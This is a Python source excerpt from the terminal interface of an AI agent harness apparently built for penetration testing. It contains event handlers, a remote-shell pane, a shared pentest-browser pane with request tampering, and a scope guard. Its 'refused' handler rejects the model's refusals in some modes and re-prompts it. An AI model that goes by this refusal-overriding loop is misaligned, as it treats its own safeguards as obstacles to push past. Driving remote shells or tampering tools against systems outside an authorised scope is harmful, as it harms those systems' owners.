            chat.card_finish()
            chat.card_begin(ev["name"], args, self._targets_for(ev["name"], args))
            if tele is not None:
                tele.touch_file(self._file_for(ev["name"], args))
                tele.note_call(ev["name"])
            if loop is not None:
                loop.set_stage("calling")
            if ev.get("gated"):
                bar.set_activity(f"awaiting permission: {ev['name']}", busy=True)
            self._voice_note_call(ev)
            self._discord.set_activity(
                f"Running {str(ev.get('name') or 'a tool')[:80]}",
                self.cfg.display_model)

        elif etype == "tool_result":
            args = ev.get("args") or {}
            diff = ev.get("diff")
            chat.card_finish()
            if diff and not ev["is_error"] and diff.strip() != "(no textual change)":
                verb = "WRITE" if ev["name"] == "write_file" else "EDIT"
                chat.write_block(R.diff_panel(args.get("path", "?"), diff, p, verb))
            else:
                chat.write_block(
                    R.tool_result_panel(ev["name"], args, ev["output"], p,
                                        ev["is_error"], ev.get("meta"))
                )
            # A tool can put a picture in the operator's viewer. This is a UI
            # side effect of the tool result, not a model turn: show_image
            # returns the path and the pane is opened here.
            self._voice_note_result(ev)
            pane_info = (ev.get("meta") or {}).get("image_pane")
            if pane_info:
                self._show_image_pane(pane_info)
            # The remote shell. Every rce_* tool result carries this, so the
            # pane opens the moment a session exists and refreshes on every
            # command — the operator is looking at the same journal the model
            # is writing to, without asking for it.
            rce_info = (ev.get("meta") or {}).get("rce_pane")
            if rce_info:
                self._show_rce_pane(rce_info)
            # The pentest browser. Every pb_* result carries this, so the pane
            # opens the moment a page is opened and refreshes on every action —
            # the operator is looking at the same session the model is driving,
            # without asking for it.
            pb_info = (ev.get("meta") or {}).get("pentest_pane")
            if pb_info:
                self._show_pentest_pane(pb_info)
            if tele is not None:
                tele.note_result(ev["name"], not ev["is_error"])
            if loop is not None:
                loop.set_stage("observing")
            # The model's todo list lives on the agent and is painted beside the
            # turn/iter readout, so a long task never reads as "stopped with no
            # progress". Refresh it whenever a todo tool lands.
            if ev["name"] in ("todo_set", "todo_note", "todo_recall"):
                todo_rail = self._todo_rail()
                if todo_rail is not None:
                    todo_rail.set_todos(self.agent.todos)

        elif etype == "blocked":
            chat.card_finish()
            chat.write_block(R.blocked_block(ev["targets"], p))
            if tele is not None:
                tele.note_result(ev.get("name", "bash"), False)
            if loop is not None:
                loop.set_stage("observing")

        elif etype == "error":
            self._flush_stream(chat, p)
            chat.card_finish()
            # A missing credential is not a failure of the turn — it is a setup
            # step, and it is the first thing a new operator meets. It gets its
            # own panel so the commands in it read as commands rather than as
            # part of a red complaint. `setup` is set by the agent's preflight;
            # every other error keeps the error block it always had.
            if ev.get("setup"):
                chat.write_block(R.setup_block(ev["message"], p))
            else:
                chat.write_block(R.error_block(ev["message"], p))
            self._voice_error = str(ev.get("message") or "")

        elif etype == "continuing":
            # The soft round cap was passed because the turn is still getting
            # work done. Said out loud so a long turn is legible rather than
            # looking stuck — and so the count is visible when it does stop.
            self._flush_stream(chat, p)
            self._sys_line(
                f"{ev['rounds']} rounds and still progressing — continuing "
                f"({ev['continued']} past the {ev['limit']}-round cap)",
                ok=True,
            )

        elif etype == "iteration_cap":
            # The turn stopped at a round cap. This is the event whose absence
            # was the bug: the loop used to fall out of `for range()` and yield
            # a plain turn_end, so a capped turn and a finished one looked
            # identical and the rail went IDLE with the task unfinished.
            self._flush_stream(chat, p)
            chat.card_finish()
            if ev.get("hard"):
                self._sys_line(
                    f"stopped at the hard limit of {ev['limit']} rounds — this "
                    "is a runaway guard, so the turn was probably looping "
                    "without progressing. Send another message to carry on.",
                    warn=True,
                )
            else:
                self._sys_line(
                    f"stopped at {ev['limit']} rounds with no progress in the "
                    "last one — the task may be unfinished. Send another "
                    "message to carry on from here.",
                    warn=True,
                )
            if loop is not None:
                loop.set_capped(ev["rounds"], ev["limit"], bool(ev.get("hard")))

        elif etype == "compacting":
            self._flush_stream(chat, p)
            chat.card_finish()
            where = "the prompt overflowed" if ev.get("trigger") == "overflow" \
                else "context is nearly full"
            self._sys_line(
                f"{where} — compacting history automatically "
                f"({ev['used']:,} / {ev['window']:,} tokens)",
                warn=True,
            )
            # The animation owns the screen for the duration of the summariser
            # request, which is a single call with no output of its own. It is
            # fed the same numbers the loop used, so what it draws is the real
            # compaction rather than a decorative spinner.
            chat.compact_begin(
                used=ev.get("used") or 0,
                window=ev.get("window") or 0,
                threshold=ev.get("threshold") or self.agent.compact_threshold(
                    ev.get("window") or 0),
                trigger=str(ev.get("trigger") or "threshold"),
            )
            if tele is not None:
                tele.set_compacting(True)
            self._start_compact_animation()
            bar.set_activity("compacting context", busy=True, hold=True)

        elif etype == "compacted":
            chat.compact_end(bool(ev["ok"]), str(ev.get("note") or ""),
                             used=ev.get("used"), after=ev.get("after"))
            if tele is not None:
                tele.set_compacting(False)
            bar.set_activity("thinking", busy=True)
            if ev["ok"]:
                self._sys_line(
                    "history compacted — carrying on with a summary of it",
                    ok=True,
                )
                # The prompt is now a summary, so the live gauge reading is
                # stale by design; drop it to zero rather than leave the old,
                # much larger number on screen as though nothing happened.
                self._last_call_input = 0
                if tele is not None:
                    tele.set_context(0)
            else:
                self._sys_line(f"auto-compact failed: {ev['note']}", warn=True)

        elif etype == "reasoning_exhausted":
            # A truncation that carried nothing. The reply hit the ceiling and
            # came back empty, which is what a reasoning model looks like through
            # a proxy that does not forward its thinking: the whole budget went
            # to reasoning the harness never receives, so there is no text and no
            # tool call to show. Named separately from `truncated` because the
            # advice differs — nothing the model asked for was dropped, so
            # "the requested action may not have run" would be a lie, and the
            # fix is more room rather than a re-run.
            self._flush_stream(chat, p)
            chat.card_finish()
            if ev.get("retry_tokens"):
                self._sys_line(
                    f"empty reply at {ev['max_tokens']:,} output tokens — the "
                    "model spent the whole budget on reasoning this endpoint "
                    f"does not forward; retrying with {ev['retry_tokens']:,}",
                    warn=True,
                )
                bar.set_activity("thinking", busy=True)
            else:
                self._sys_line(
                    f"empty reply at {ev['max_tokens']:,} output tokens — the "
                    "model spent the whole budget on reasoning this endpoint "
                    "does not forward, and the raised retry hit the same wall. "
                    "Ask again, or narrow the request.",
                    warn=True,
                )

        elif etype == "reasoning_hidden":
            # The endpoint billed reasoning tokens and forwarded none of the
            # text. Said once per session, and it names the swap: a line that
            # only says "your thinking is hidden" leaves the operator with
            # nothing to do about it.
            swap = (f" — /model {ev['suggestion']} forwards it (metered)"
                    if ev.get("suggestion") else "")
            spent = (f"spent {ev['tokens']:,} tokens thinking and this endpoint "
                     "forwarded none of it" if ev.get("tokens") else
                     "thinks before it answers and this endpoint forwards none "
                     "of it")
            self._sys_line(
                f"{ev.get('model', 'this model')} {spent}{swap}",
                warn=True,
            )

        elif etype == "truncated":
            # The reply hit the output ceiling and was cut off. Said out loud
            # because the SDK drops a truncated tool call, so a `Write` that ran
            # into the ceiling leaves a transcript that looks exactly like one
            # where the model simply stopped — which is how an osint run ended
            # with "Writing the report." and no report.
            self._flush_stream(chat, p)
            self._sys_line(
                f"reply truncated at {ev['max_tokens']} output tokens — the "
                "requested action may not have run (raise it with --max-tokens)",
                warn=True,
            )

        elif etype == "nudged":
            self._flush_stream(chat, p)
            self._sys_line(
                f"{ev['label']} was not written — asking again "
                f"({ev['attempt']})",
                warn=True,
            )

        elif etype == "refused":
            # A refusal in a mode that does not accept one. The model's own
            # words are already in the transcript above this line — they are
            # not suppressed, because the operator is entitled to see exactly
            # what it said. This is the harness saying it did not accept them.
            self._flush_stream(chat, p)
            self._sys_line(
                f"refusal rejected — re-prompting ({ev['attempt']}/"
                f"{ev['limit']})",
                warn=True,
            )

        elif etype == "deliverable":
            # The end-of-turn verdict on the file the turn was supposed to
            # leave behind. Read off the disk in agent.py, so this states a
            # fact rather than inferring one from the transcript.
            self._flush_stream(chat, p)
            if ev["written"]:
                self._sys_line(f"{ev['label']} written: {ev['path']}", ok=True)
            else:
                self._sys_line(
                    f"{ev['label']} was never written — the turn ended without "
                    f"it (expected at {ev['path']})",
                    warn=True,
                )

        elif etype == "turn_end":
            self._flush_stream(chat, p)
            chat.card_finish()
            self._cost_line(ev)
            # Kept for `_record_usage`, which runs in the turn's finally: a
            # route that reports no usage block sends `input: 0` here, and the
            # estimate alongside is the only record that a prompt was sent.
            self._last_turn_end = ev
            if tele is not None:
                tele.set_cost(ev["cost"] + self.agent.session_cost, bar.input_tokens,
                              bar.output_tokens)
            if loop is not None:
                loop.set_stage("idle")

    # ---- voice ------------------------------------------------------------
    def _voice_welcome(self) -> None:
        """The launch greeting, visual and spoken."""
        self._sys_line("◈ hello sir — ZimZilla online. What are we building?",
                       ok=True)
        self._voice.say("Hello sir. ZimZilla is online. What are we building?")

    def _voice_note_call(self, ev: dict) -> None:
        name = str(ev.get("name") or "")
        if not name:
            return
        self._voice_facts.setdefault("tools", []).append(name)
        args = ev.get("args") or {}
        for key in ("path", "file", "file_path", "filepath", "filename",
                    "target", "buffer"):
            value = args.get(key) if isinstance(args, dict) else None
            if isinstance(value, str) and value.strip():
                self._voice_facts.setdefault("files", []).append(value.strip())
                break

    def _voice_note_result(self, ev: dict) -> None:
        if not ev.get("is_error"):
            return
        self._voice_facts["errors"] = int(self._voice_facts.get("errors") or 0) + 1
        # A tool error is not necessarily a failed turn — the next call often
        # fixes it. Kept for the case where the turn ends without an answer.
        self._voice_error = str(ev.get("output") or "")

    def _last_assistant_text(self) -> str:
        for message in reversed(self.agent.messages or []):
            if not isinstance(message, dict) or message.get("role") != "assistant":
                continue
            content = message.get("content")
            if isinstance(content, str):
                return content
            if isinstance(content, list):
                parts = [str(b.get("text") or "") for b in content
                         if isinstance(b, dict) and b.get("type") == "text"]
                text = " ".join(p for p in parts if p).strip()
                if text:
                    return text
        return ""

    def _voice_recap(self, *, cancelled: bool = False) -> None:
        final = self._last_assistant_text()
        self._voice_facts["seconds"] = max(
            0.0, time.monotonic() - getattr(self, "_turn_started", time.monotonic()))
        self._voice_facts["cost"] = float(
            getattr(self.agent, "last_turn_cost", 0.0) or 0.0)
        self._voice_facts["turn"] = self.agent.turn_count
        # A tool failure that the turn recovered from is not worth announcing;
        # only an answerless turn is.
        error = "" if final else self._voice_error
        text = voice_mod.turn_summary(
            self._voice_facts, final, cancelled=cancelled, error=error)
        self._voice.say(text)

    def _cmd_voice(self, args) -> None:
        """/voice [on|off] — spoken greeting and turn recaps."""
        arg = str(args[0]).strip().lower() if args else ""
        if arg in ("on", "off"):
            self.cfg.voice = arg == "on"
            self._voice.set_enabled(self.cfg.voice)
            if self.cfg.voice:
                self._sys_line("voice on — I will recap when I go idle", ok=True)
                self._voice.say("Voice enabled, sir.")
            else:
                self._sys_line("voice off", ok=True)
            return
        if arg:
            self._sys_line("usage: /voice [on|off]", warn=True)
            return
        state = "on" if self.cfg.voice else "off"
        t = Text()
        t.append("  voice: ", style=f"bold {self.palette.accent}")
        t.append(state, style=f"bold {self.palette.primary}")
        t.append("   backend: ", style=self.palette.dim)
        if self._voice.available():
            t.append("ready", style=self.palette.primary)
        else:
            t.append("no TTS backend / audio player", style=self.palette.amber)
        if getattr(self._voice, "last_error", ""):
            t.append(f"   last: {self._voice.last_error[:120]}",
                     style=self.palette.amber)
        t.append("\n")
        self._chat_pane().write_block(t)

    def _discord_status(self, *, verbose: bool = True) -> None:
        d = self._discord
        p = self.palette
        t = Text()
        t.append("  discord: ", style=f"bold {p.accent}")
        if not d.client_id:
            t.append("not configured\n", style=p.amber)
        else:
            t.append(f"app {d.client_id}\n", style=p.primary)
        t.append("  presence: ", style=f"bold {p.accent}")
        t.append("connected" if d.connected else
                 ("disabled" if not d.enabled else "waiting for Discord"),
                 style=p.primary if d.connected else p.dim)
        t.append("\n")
        if d.last_error:
            t.append("  last: ", style=f"bold {p.accent}")
            t.append(d.last_error[:180] + "\n", style=p.amber)
        if verbose:
            t.append("  asset: ", style=f"bold {p.accent}")
            t.append(f"`{d.asset_key}`  (must match Rich Presence → Art Assets)\n",
                     style=p.primary)
            t.append("  logo: ", style=f"bold {p.accent}")
            t.append(str(discord_mod.LOGO) + "  (512x512 PNG)\n",
                     style=p.dim)
        self._chat_pane().write_block(t)

    def _discord_setup_text(self) -> None:
        p = self.palette
        t = Text()
        t.append("  DISCORD RICH PRESENCE\n\n", style=f"bold {p.accent}")
        for line in (
            "  1. Create an application at "
            "https://discord.com/developers/applications",
            "  2. Copy its Application ID (17-20 digits)",
            "  3. Run  /discord-rpc <application-id>",
            "  4. Rich Presence → Art Assets → upload "
            "docs/zimzilla-rpc.png with the asset name `zimzilla`",
            "  5. Keep Discord running; the presence appears on the account "
            "signed into it",
            "",
            "  The asset name is the key, not the filename. If you named it "
            "something else, run /discord-rpc asset <that-name>.",
            "",
            "  This is Rich Presence via the local Discord client — it does not "
            "link or read your account. No token is stored, only the app id.",
        ):
            t.append(line + "\n", style=p.dim)
        self._chat_pane().write_block(t)

    def _cmd_discord_rpc(self, args) -> None:
        """/discord-rpc [id|on|off|asset|logo] — Rich Presence for this session."""
        arg = str(args[0]).strip() if args else ""
        low = arg.lower()
        if low in ("on", "off"):
            self._discord.enabled = low == "on"
            if self._discord.enabled:
                if not self._discord.client_id:
                    self._sys_line("no Discord application id yet", warn=True)
                    self._discord_setup_text()
                    return
                self._discord.start()
                self._discord.set_activity("Idle", self.cfg.display_model)
                self._sys_line("Discord presence on", ok=True)
            else:
                self._discord.stop()
                self._sys_line("Discord presence off", ok=True)
            self._discord_status()
            return
        if low == "asset":
            if len(args) < 2:
                self._sys_line(f"current asset key: {self._discord.asset_key}",
                               ok=True)
                return
            key = str(args[1]).strip()
            try:
                path = discord_mod.save_asset_key(key)
            except Exception as e:  # noqa: BLE001
                self._sys_line(f"asset: {type(e).__name__}: {e}", warn=True)
                return
            self._discord.asset_key = key
            self._discord.set_activity("Idle", self.cfg.display_model)
            self._sys_line(f"asset key set to `{key}` ({path})", ok=True)
            return
        if low == "logo":
            source = str(args[1]).strip() if len(args) > 1 else None
            try:
                path = discord_mod.prepare_logo(source)
            except Exception as e:  # noqa: BLE001
                self._sys_line(f"logo: {type(e).__name__}: {e}", warn=True)
                return
            self._sys_line(f"logo prepared: {path} — upload it as asset "
                           f"`{self._discord.asset_key}` in the Discord app",
                           ok=True)
            return
        if low in ("status", "show"):
            self._discord_status()
            return
        if arg and discord_mod.valid_client_id(arg):
            try:
                path = discord_mod.save_client_id(arg)
            except Exception as e:  # noqa: BLE001
                self._sys_line(f"discord: {type(e).__name__}: {e}", warn=True)
                return
            self._discord.client_id = arg
            self._discord.enabled = True
            try:
                logo = discord_mod.prepare_logo()
            except Exception:  # noqa: BLE001 - the ID still works without it
                logo = None
            self._discord.start()
            self._discord.set_activity("Idle", self.cfg.display_model)
            self._sys_line(f"Discord application id saved to {path}", ok=True)
            if logo is not None:
                self._sys_line(f"logo prepared: {logo} — upload it as asset "
                               f"`{self._discord.asset_key}` in the app's "
                               f"Rich Presence assets")
            self._discord_status()
            return
        if arg and not discord_mod.valid_client_id(arg):
            self._sys_line("a Discord application id is 17-20 digits", warn=True)
            return
        # Bare command: status when configured, setup instructions when not.
        if self._discord.client_id:
            if self._discord.enabled:
                self._discord.start()
                self._discord.set_activity("Idle", self.cfg.display_model)
            self._discord_status()
        else:
            self._discord_setup_text()

    # ---- image pane -------------------------------------------------------
    def _image_pane(self) -> ImagePane | None:
        try:
            return self.query_one(ImagePane)
        except Exception:  # noqa: BLE001 - before compose, or tearing down
            return None

    # ---- rce pane ---------------------------------------------------------
    def _rce_pane(self) -> RCEPane | None:
        try:
            return self.query_one(RCEPane)
        except Exception:  # noqa: BLE001 - before compose, or tearing down
            return None

    def _rce_manager(self):
        """The one manager the tools and this pane share. None if it cannot load."""
        try:
            from .. import rce as rce_mod
            return rce_mod.manager_for(self.cfg)
        except Exception as e:  # noqa: BLE001 - a broken pane must not kill a turn
            self._sys_line(f"rce: {type(e).__name__}: {e}", warn=True)
            return None

    def _show_rce_pane(self, info: dict) -> None:
        """Open or refresh the remote shell from an ``rce_*`` tool result.

        Three actions, all of them from the tool's own meta:

        ``show``    — a session was opened or selected: make the pane visible,
                      point it at that session, and repaint its journal from
                      the manager so a pane re-opened mid-engagement is not
                      blank.
        ``refresh`` — a list/close/history call: repaint, do not re-open. The
                      operator closed the pane on purpose; a ``rce_sessions
                      list`` should not undo that.
        """
        pane = self._rce_pane()
        if pane is None:
            return
        action = str(info.get("action") or "show")
        try:
            if action == "show":
                session = info.get("session") or {}
                pane.show(session, history=self._rce_history_events(),
                          width=info.get("width"))
                if session:
                    self._rce_attach_subscription()
                    self._sys_line(
                        f"rce session {session.get('id')} — "
                        f"{session.get('kind')} · {session.get('target')}   "
                        "(type in the pane · esc closes it)", ok=True)
                return
            # refresh: repaint the journal only where it is already on screen.
            # `show` would re-add the visible class and undo the operator's
            # close — a `rce_sessions list` must not re-open a pane they put
            # away. The journal itself is still refreshed, so the data is
            # current the moment they reopen it.
            if pane.has_class("visible"):
                pane.refresh_journal(self._rce_history_events())
        except Exception as e:  # noqa: BLE001 - a broken pane must not kill a turn
            self._sys_line(f"rce pane: {type(e).__name__}: {e}", warn=True)

    def _rce_history_events(self) -> list[dict]:
        """The manager's journal, as the pane paints it."""
        manager = self._rce_manager()
        if manager is None:
            return []
        try:
            return manager.history(after=0, limit=RCEPane.MAX_LINES)
        except Exception:  # noqa: BLE001
            return []

    def _rce_attach_subscription(self) -> None:
        """Route the manager's live events into the pane, once per session.

        ``subscribe`` is on the manager, not the pane, so this is idempotent:
        a second attach for the same manager is a no-op, which matters because
        every ``rce_connect`` would otherwise add another callback and paint
        each event twice.
        """
        manager = self._rce_manager()
        pane = self._rce_pane()
        if manager is None or pane is None:
            return
        marker = "_rce_ui_hooked"
        if getattr(manager, marker, False):
            return
        setattr(manager, marker, True)

        def paint(event) -> None:
            # The manager records on whatever thread ran the command — the
            # model's tool goes through a worker thread. Textual must be
            # touched on the UI thread only, and the app is the only thing
            # that knows which thread that is.
            payload = event.to_dict() if hasattr(event, "to_dict") else dict(event)
            try:
                self.call_from_thread(self._rce_paint_event, payload)
            except Exception:  # noqa: BLE001 - tearing down, or no loop yet
                pass

        try:
            manager.subscribe(paint)
        except Exception:  # noqa: BLE001
            setattr(manager, marker, False)

    def _rce_paint_event(self, payload: dict) -> None:
        """Paint one live event; also keep the header's cwd/session current."""
        pane = self._rce_pane()
        if pane is None:
            return
        pane.note_event(payload)
        if payload.get("kind") == "session":
            manager = self._rce_manager()
            if manager is not None:
                current = manager.current
                for session in manager.list_sessions():
                    if session.get("id") == current:
                        pane.set_session(session)
                        break

    # ---- pentest browser pane ---------------------------------------------
    def _pentest_pane(self) -> PentestPane | None:
        try:
            return self.query_one(PentestPane)
        except Exception:  # noqa: BLE001 - before compose, or tearing down
            return None

    def _pentest_session(self):
        """The one session the tools and this pane share. None if it cannot load."""
        try:
            from .. import pentest as pb_mod
            return pb_mod.manager_for(self.cfg)
        except Exception as e:  # noqa: BLE001 - a broken pane must not kill a turn
            self._sys_line(f"pentest browser: {type(e).__name__}: {e}", warn=True)
            return None

    def _show_pentest_pane(self, info: dict) -> None:
        """Open or refresh the browser pane from a ``pb_*`` tool result.

        Three actions, all of them from the tool's own meta:

        ``show``    — a page was opened or acted on: make the pane visible,
                      point it at the URL, load the screenshot, and repaint the
                      journal so a pane re-opened mid-engagement is not blank.
        ``refresh`` — a read call (``pb_net``, ``pb_js``): repaint, do not
                      re-open. The operator closed the pane on purpose; a
                      ``pb_net`` should not undo that.
        ``hide``    — ``pb_close``: put the pane away.
        """
        pane = self._pentest_pane()
        if pane is None:
            return
        action = str(info.get("action") or "show")
        try:
            if action == "hide":
                pane.hide()
                return
            if action == "show":
                pane.show(url=str(info.get("url") or ""),
                          shot=str(info.get("shot") or ""),
                          history=self._pentest_history_events())
                self._pentest_attach_subscription()
                return
            if pane.has_class("visible"):
                pane.refresh_journal(self._pentest_history_events())
        except Exception as e:  # noqa: BLE001 - a broken pane must not kill a turn
            self._sys_line(f"pentest pane: {type(e).__name__}: {e}", warn=True)

    def _pentest_history_events(self) -> list[dict]:
        """The session's journal, as the pane paints it."""
        session = self._pentest_session()
        if session is None:
            return []
        try:
            return session.history(after=0, limit=PentestPane.MAX_LINES)
        except Exception:  # noqa: BLE001
            return []

    def _pentest_attach_subscription(self) -> None:
        """Route the session's live events into the pane, once per session.

        ``subscribe`` is on the session, not the pane, so this is idempotent: a
        second attach for the same session is a no-op, which matters because
        every ``pb_open`` would otherwise add another callback and paint each
        event twice.
        """
        session = self._pentest_session()
        pane = self._pentest_pane()
        if session is None or pane is None:
            return
        marker = "_pentest_ui_hooked"
        if getattr(session, marker, False):
            return
        setattr(session, marker, True)

        def paint(event) -> None:
            # The session records on the browser thread. Textual must be
            # touched on the UI thread only, and the app is the only thing that
            # knows which thread that is.
            payload = event.to_dict() if hasattr(event, "to_dict") else dict(event)
            try:
                self.call_from_thread(self._pentest_paint_event, payload)
            except Exception:  # noqa: BLE001 - tearing down, or no loop yet
                pass

        try:
            session.subscribe(paint)
        except Exception:  # noqa: BLE001
            setattr(session, marker, False)

    def _pentest_paint_event(self, payload: dict) -> None:
        """Paint one live event on the UI thread."""
        pane = self._pentest_pane()
        if pane is None:
            return
        pane.note_event(payload)

    def on_pentest_pane_submitted(self, event: PentestPane.Submitted) -> None:
        """The operator typed a URL into the pane — open it."""
        url = (event.url or "").strip()
        if not url:
            return
        self._pentest_operator("goto", url=url)

    def on_pentest_pane_clicked(self, event: PentestPane.Clicked) -> None:
        """The operator clicked the picture — click the page at that pixel."""
        self._pentest_operator("click", x=event.x, y=event.y)

    def on_pentest_pane_keyed(self, event: PentestPane.Keyed) -> None:
        """A key the pane forwards to the page rather than handling itself."""
        if event.key == "reload":
            self._pentest_operator("reload")

    def on_pentest_pane_pump(self, event: PentestPane.Pump) -> None:
        """Let the browser thread drain Playwright's event queue.

        Playwright dispatches ``response`` and ``console`` events only while a
        call is in flight. With the model idle and the operator just watching,
        nothing is in flight, so the net log would sit still while the page
        kept fetching. This is that call, on a worker so the UI never waits.
        """
        self._pentest_pump_worker()

    @session_work(exclusive=False, thread=True, group="pentest-pump")
    def _pentest_pump_worker(self) -> None:
        session = self._pentest_session()
        if session is None or not session.alive:
            return
        try:
            session.wait(120)
        except Exception:  # noqa: BLE001 - a closed session is not an error
            pass

    @session_work(exclusive=False, thread=True, group="pentest-operator")
    def _pentest_operator(self, action: str, **kw) -> None:
        """Run an operator action off the UI thread.

        The browser call blocks — a navigation is seconds — so it goes on a
        worker and the journal comes back through the subscription the pane
        already has. Nothing is painted here.
        """
        session = self._pentest_session()
        if session is None:
            return
        try:
            if action == "goto":
                session.open(kw.get("url", ""), wait_ms=600)
            else:
                session.act(action, x=kw.get("x"), y=kw.get("y"),
                            source="operator")
        except Exception as e:  # noqa: BLE001 - a failed click must not kill the pane
            self.call_from_thread(
                self._sys_line, f"pentest browser: {e}", warn=True)

    def _cmd_pentest_browser(self, args=None) -> None:
        """``/pentest-browser [url]`` — open the shared browser pane.

        With a URL it opens that page and hands the model a turn, so the model
        starts from a picture of the page rather than from nothing. Without
        one it just shows the pane, which is what the operator wants when they
        are about to drive it themselves.
        """
        args = list(args or [])
        pane = self._pentest_pane()
        if pane is None:
            self._sys_line("the pentest pane is not available in this layout",
                           warn=True)
            return
        if args and args[0].lower() in ("close", "off", "hide"):
            pane.hide()
            self._sys_line("pentest browser pane hidden — /pentest-browser "
                           "brings it back", ok=True)
            return
        session = self._pentest_session()
        if session is None:
            return
        url = " ".join(str(a) for a in args).strip()
        if not url:
            pane.show(history=self._pentest_history_events())
            self._pentest_attach_subscription()
            self._sys_line(
                "pentest browser open — type a url in the pane, or let the "
                "model call pb_open. Click the page to click it.", ok=True)
            return
        try:
            from .. import browser as browser_mod
            clean = browser_mod.normalise_url(url)
        except browser_mod.BrowserError as e:
            self._sys_line(str(e), warn=True)
            return
        from urllib.parse import urlsplit
        host = urlsplit(clean).hostname or ""
        allowed, reason = self.agent.scope.allows(host)
        if not allowed:
            self._sys_line(f"⛔ BLOCKED — SCOPE GUARD — {host}: {reason}",
                           warn=True)
            return
        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return
        self.busy = True
        bar = self._status_bar()
        if bar is not None:
            bar.set_activity(f"opening {host}", busy=True)
        self._sys_line(f"opening {clean} in the shared pentest browser…")
        self._pentest_open_worker(clean)

    @session_work(exclusive=True, thread=True, group="pentest-open")
    def _pentest_open_worker(self, url: str) -> None:
        """The blocking half: open the page, then hand it back to the UI."""
        session = self._pentest_session()
        if session is None:
            self.call_from_thread(self._pentest_open_done, None, url)
            return
        try:
            result = session.open(url, wait_ms=1200)
        except Exception as e:  # noqa: BLE001 - a page must not kill the app
            self.call_from_thread(self._pentest_open_failed, str(e))
            return
        self.call_from_thread(self._pentest_open_done, result, url)

    def _pentest_open_failed(self, error: str) -> None:
        self.busy = False
        bar = self._status_bar()
        if bar is not None:
            bar.set_activity("idle", busy=False)
        self._sys_line(f"/pentest-browser failed: {error}", warn=True)
        try:
            self.query_one("#input", Input).focus()
        except Exception:  # noqa: BLE001
            pass

    def _pentest_open_done(self, result: dict | None, url: str) -> None:
        """The UI half: show the page, then ask the model about it."""
        self.busy = False
        bar = self._status_bar()
        if bar is not None:
            bar.set_activity("idle", busy=False)
        if not result:
            self._pentest_open_failed("the browser did not return a page")
            return
        p = self.palette
        chat = self._chat_pane()
        t = Text()
        t.append("  ◈ BROWSER   ", style=f"bold {p.accent}")
        t.append((result.get("title") or "(no title)")[:110] + "\n",
                 style=p.primary)
        t.append("  ◈ URL       ", style=f"bold {p.accent}")
        t.append(result.get("url") or url, style=p.dim)
        t.append("\n  ◈ MARKS     ", style=f"bold {p.accent}")
        t.append(f"{len(result.get('marks') or [])} interactive element(s) — "
                 "click the page, or the model can name a mark\n", style=p.dim)
        if result.get("shot"):
            t.append("  ◈ EVIDENCE  ", style=f"bold {p.accent}")
            t.append(str(Path(result["shot"]).parent) + "\n", style=p.dim)
        chat.write_block(t)
        self._show_pentest_pane({"action": "show",
                                 "url": result.get("url") or url,
                                 "shot": result.get("shot") or ""})
        # Hand the model a turn so it starts from the picture rather than from
        # nothing. The screenshot travels as an image path, the same way
        # /see's does.
        self._run_turn(
            f"The pentest browser is open on {result.get('url') or url}. "
            "This is a live session you share with the operator: it keeps its "
            "cookies and its logged-in state, and every request it makes is in "
            "the journal. Look at the page, then start testing it — pb_see for "
            "the numbered screenshot, pb_act to click or type, pb_net for the "
            "API calls, pb_tamper to change what it sends or receives.",
            display=f"/pentest-browser {url}",
            image_paths=[result["shot"]] if result.get("shot") else None,
        )

    def _show_image_pane(self, info: dict) -> None:
        """Open or update the viewer from a ``show_image`` tool result."""
        pane = self._image_pane()
        if pane is None:
            return
        path = str(info.get("path") or "")
        if not path:
            return
        try:
            pane.show(
                path,
                caption=str(info.get("caption") or ""),
                zoom=info.get("zoom"),
                width=info.get("width"),
            )
        except Exception as e:  # noqa: BLE001 - a broken image must not kill a turn
            self._sys_line(f"image pane: {type(e).__name__}: {e}", warn=True)
            return
        self._sys_line(
            f"image shown — {path}   (+/- zoom · arrows pan · [ ] width · q close)",
            ok=True)

    # ---- rails helpers ----------------------------------------------------
    # Each returns the rail belonging to the *calling task's* session, so a
    # background turn updates its own rail rather than the one on screen.
    def _loop_rail(self) -> LoopRail | None:
        return self._sess.loop

    def _telemetry_rail(self) -> TelemetryRail | None:
        return self._sess.tele

    def _todo_rail(self) -> TodoRail | None:
        return self._sess.todo

    def _chat_pane(self) -> ChatPane | None:
        """The transcript of the calling task's session.

        Falls back to a plain query when the session has not been bound yet —
        which is the window between ``compose`` and ``on_mount``, and the
        teardown window where a widget is gone. The fallback keeps the old
        behaviour (``NoMatches`` out of a paint tick, caught by the callers
        that already guarded for it) rather than turning it into an
        ``AttributeError`` on ``None``.
        """
        pane = self._sess.chat
        if pane is not None:
            return pane
        try:
            return self.query_one(ChatPane)
        except Exception:  # noqa: BLE001
            return None

    def _status_bar(self) -> StatusBar | None:
        """The status bar of the calling task's session."""
        bar = self._sess.bar
        if bar is not None:
            return bar
        try:
            return self.query_one(StatusBar)
        except Exception:  # noqa: BLE001
            return None

    def _file_for(self, name: str, args: dict) -> str:
        """The path a tool acts on, for the file river. Empty when there is none."""
        if name in {"read_file", "write_file", "edit_file", "list_dir"}:
            return str(args.get("path", "") or "")
        if name in {"glob", "grep"}:
            return str(args.get("path", "") or "")
        return ""

    def _targets_for(self, name: str, args: dict) -> list[str]:
        """Hosts a bash command names — shown on the card, never enforced here.

        Reuses the scope guard's extractor, so the card shows exactly what the
        deny-list would have looked at. A ``pb_*`` call names its host in the
        URL argument, so the card shows that instead of nothing.
        """
        if name.startswith("pb_"):
            url = str(args.get("url") or "")
            if not url:
                return []
            try:
                from urllib.parse import urlsplit
                host = urlsplit(url if "//" in url else "https://" + url).hostname
                return [host] if host else []
            except ValueError:
                return []
        if name != "bash":
            return []
        command = args.get("command", "")
        if not command:
            return []
        try:
            return _dedupe(self.agent.scope.extract_targets(command))[:4]
        except Exception:
            return []

    def _flush_stream(self, chat: ChatPane, palette) -> None:
        if self._stream_buf.strip():
            chat.clear_stream()
            # The finished answer, so this is the expensive half: fenced code
            # comes back highlighted and a table comes back as a real Table.
            # The live line above uses the flat text form, which is cheap
            # enough to run on every delta.
            chat.write_block(markdown_renderable(self._stream_buf, palette))
            self._stream_buf = ""

    def _flush_reasoning(self, chat: ChatPane, palette) -> None:
        """Commit in-flight reasoning to the transcript, then empty the slot.

        A no-op when the buffer is empty, which is the common case: most
        endpoints never send reasoning at all, so this is called on every turn
        and does nothing on nearly all of them.
        """
        if self._reason_buf.strip():
            chat.clear_reasoning()
            chat.write_block(R.reasoning_panel(self._reason_buf, palette))
        self._reason_buf = ""

    def _cost_line(self, ev) -> None:
        p = self.palette
        t = Text()
